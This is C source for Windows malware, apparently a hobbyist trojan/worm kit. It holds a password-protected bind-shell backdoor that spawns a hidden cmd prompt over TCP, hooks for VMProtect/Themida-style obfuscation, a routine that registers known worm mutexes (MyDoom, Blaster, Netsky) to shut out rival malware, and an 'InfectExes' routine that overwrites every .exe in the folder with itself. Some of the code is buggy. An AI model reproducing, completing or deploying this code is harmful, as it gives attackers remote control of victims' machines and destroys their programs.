//#define WIN32_LEAN_AND_MEAN

#include "config.h"
#pragma comment(lib, "ws2_32.lib")
#include "defs.h"


int Install(char *mypath);
int NoRivals(void);


void Backdoor(void) {
	STARTUPINFO si;
	struct sockaddr_in sa;
	PROCESS_INFORMATION pi;
	int s, i = -1, slide = 0;
	char buffer[200];
 

	#if VMPROTECT
	VMProtectBegin("newstar-backdoor");
#endif


#if CODEVIRT
	VIRTUALIZER_START
#endif
#if	THEMIDA
	VM_START
#endif
#if	EXECRYPT
	CRYPT_START
#endif


	WSADATA HWSAdata;
	WSAStartup(MAKEWORD(2,2), &HWSAdata);
 
	s = WSASocket(AF_INET, SOCK_STREAM, IPPROTO_TCP, 0, 0, 0);
 
	sa.sin_family = AF_INET;
	sa.sin_port = htons(BindShellPort);
	sa.sin_addr.s_addr = htonl(INADDR_ANY);
 
	bind(s, (struct sockaddr *) &sa, 16);
	listen(s, 1);
	s = accept(s, (struct sockaddr *)&sa, NULL);
 

	memset(buffer,'\0',sizeof(buffer));
	recv(s, buffer, sizeof(buffer), 0);
	//while(buffer[i++] != '\0') buffer[i] -= ++slide;
	if(!(strcmp(buffer,BindShellPass) == 0)) {
		send(s,"Invalid Password",16,0); // Argument 3, size of a string begins with 0 and be sure to add the string terminator also, so the size of that string is 16.
		closesocket(s);
		return;
	} else send(s,"Hai there! =)",13,0);
 
	si.cb = sizeof(si);
	si.wShowWindow = SW_HIDE;
	si.dwFlags = STARTF_USESHOWWINDOW+STARTF_USESTDHANDLES;
	si.hStdInput = si.hStdOutput = si.hStdError = (void *) 2;
 
	si.lpDesktop = si.lpTitle = (char *) 0x0000;
	si.lpReserved2 = NULL;
	CreateProcess(NULL, "cmd", NULL, NULL, TRUE, 0, NULL, NULL, (STARTUPINFO*)&si, &pi);


	#if VMPROTECT
	VMProtectEnd();
#endif
#if EXECRYPT
	CRYPT_END
#endif
#if CODEVIRT
	VIRTUALIZER_END
#endif
#if THEMIDA
	VM_END
#endif
}


int InfectExes(void);


const char AbinMSG[] = {BIN_MESSAGE};
const char RUNJ[] = "\x43\x72\x65\x61\x74\x65\x64\x20\x62\x79\x20\x42\x75\x6c\x6c"
"\x20\x4d\x6f\x6f\x73\x65\x20\x28\x46\x6f\x72\x6d\x65\x72\x6c\x79\x20\x41\x54\x4d"
"\x4c\x29\x20\x75\x6e\x64\x65\x72\x20\x74\x68\x65\x20\x47\x50\x4c\x2e";


int main(void)
{
	char ThisPath[256];
	FILE *myfile = fopen(ThisPath,"rb");

	CreateMutex(NULL,0,ModuleMutex);
	if(GetLastError() == ERROR_ALREADY_EXISTS) return 1;
#ifdef FIU_TECHNIQUE
	
	GetModuleFileName(NULL,ThisPath,sizeof(ThisPath));
	
#endif
			__asm{or eax,eax
		or eax,eax
		or eax,eax};



	Backdoor();

		__asm{or ebx,ebx
		or ebx,ebx
		or ebx,ebx};
}



#ifdef KILL_OTHER_MAL
int NoRivals(void)
{
	CreateMutex(NULL,0,"SwebSipcSmtxS0"); // MyDoom
	CreateMutex(NULL,0,"BILLY"); // Blaster
	CreateMutex(NULL,0,"stormfucker"); // Storm Worm
	CreateMutex(NULL,0, "AdmMoodownJKIS003"); // ----Netsky BEGIN-----
	CreateMutex(NULL,0, "(S)(k)(y)(N)(e)(t)");
	CreateMutex(NULL,0, "____--->>>>U<<<<--____");
	CreateMutex(NULL,0, "NetDy_Mutex_Psycho");
	CreateMutex(NULL,0, "_-=oOOSOkOyONOeOtOo=-_");
	CreateMutex(NULL,0, "SyncMutex_USUkUyUnUeUtUU");
	CreateMutex(NULL,0, "SyncMutex_USUkUyUnUeUtU");
	CreateMutex(NULL,0, "Protect_USUkUyUnUeUtU_Mutex");
	CreateMutex(NULL,0, "89845848594808308439858307378280987074387498739847");
	CreateMutex(NULL,0, "_-oOaxX|-+S+-+k+-+y+-+N+-+e+-+t+-|XxKOo-_");
	CreateMutex(NULL,0, "_-oO]xX|-S-k-y-N-e-t-|Xx[Oo-_");
	CreateMutex(NULL,0, "Bgl_*L*o*o*s*e*");
	CreateMutex(NULL,0, "NetDy_Mutex_Psycho");
	CreateMutex(NULL,0, "Rabbo_Mutex");
	CreateMutex(NULL,0, "Rabbo");
	CreateMutex(NULL,0, "SkYnEt_AVP");
	CreateMutex(NULL,0, "KO[SkyNet.cz]SystemsMutex");
	CreateMutex(NULL,0, "MI[SkyNet.cz]SystemsMutex");
	CreateMutex(NULL,0, "Netsky AV Guard");
	CreateMutex(NULL,0, "LK[SkyNet.cz]SystemsMutex");
	CreateMutex(NULL,0, "[SkyNet.cz]SystemsMutex");
	CreateMutex(NULL,0, "AdmSkynetJKIS003"); 
	CreateMutex(NULL,0, "SkyNet-Sasser"); 
	CreateMutex(NULL,0, "S-k-y-n-e-t--A-n-t-i-v-i-r-u-s-T-e-a-m"); 
	CreateMutex(NULL,0, "MuXxXxTENYKSDesignedAsTheFollowerOfSkynet-D"); 
	CreateMutex(NULL,0, "Jobaka3");
	CreateMutex(NULL,0, "Jobaka3l");
	CreateMutex(NULL,0, "JumpallsNlsTillt");
	CreateMutex(NULL,0, "SkynetSasserVersionWithPingFast");
	CreateMutex(NULL,0, "SkynetNotice");
	CreateMutex(NULL,0, "'D'r'o'p'p'e'd'S'k'y'N'e't'");
	CreateMutex(NULL,0,"~~~Bloodred~~~owns~~~you~~~xoxo~~~2004"); // ---- Netsky END ------
	return 0;
}
#endif

#ifdef INFECT_EXES
int InfectExes(void)
{
	char MyFile[256];
	HANDLE hFile;
	WIN32_FIND_DATA w32FileData;

		__asm{
		or eax,eax
		or eax,eax
		or eax,eax
		};

#if VMPROTECT
	VMProtectBegin("blaster");
#endif

#if CODEVIRT
	VIRTUALIZER_START
#endif
#if	THEMIDA
	VM_START
#endif
#if	EXECRYPT
	CRYPT_START
#endif

	GetModuleFileName(NULL,MyFile,sizeof(MyFile));



	if((hFile = FindFirstFile("*.exe",&w32FileData))==INVALID_HANDLE_VALUE) return 1;
	else if(w32FileData.cFileName==MyFile) goto up;
	else {
		SetFileAttributes(w32FileData.cFileName,FILE_ATTRIBUTE_NORMAL);
		CopyFile(MyFile,w32FileData.cFileName,FALSE);
up:
		while(FindNextFile(hFile,&w32FileData)!=0) {
			if(w32FileData.cFileName==MyFile) continue;
			else {
				SetFileAttributes(w32FileData.cFileName,FILE_ATTRIBUTE_NORMAL);
				CopyFile(MyFile,w32FileData.cFileName,FALSE);
			}
		}
	}

#if VMPROTECT
	VMProtectEnd();
#endif
#if EXECRYPT
	CRYPT_END
#endif

#if CODEVIRT
	VIRTUALIZER_END
#endif
#if THEMIDA
	VM_END
#endif


	__asm{or ebx,ebx
		or ebx,ebx
		or ebx,ebx};


	return 0;
}
#endif
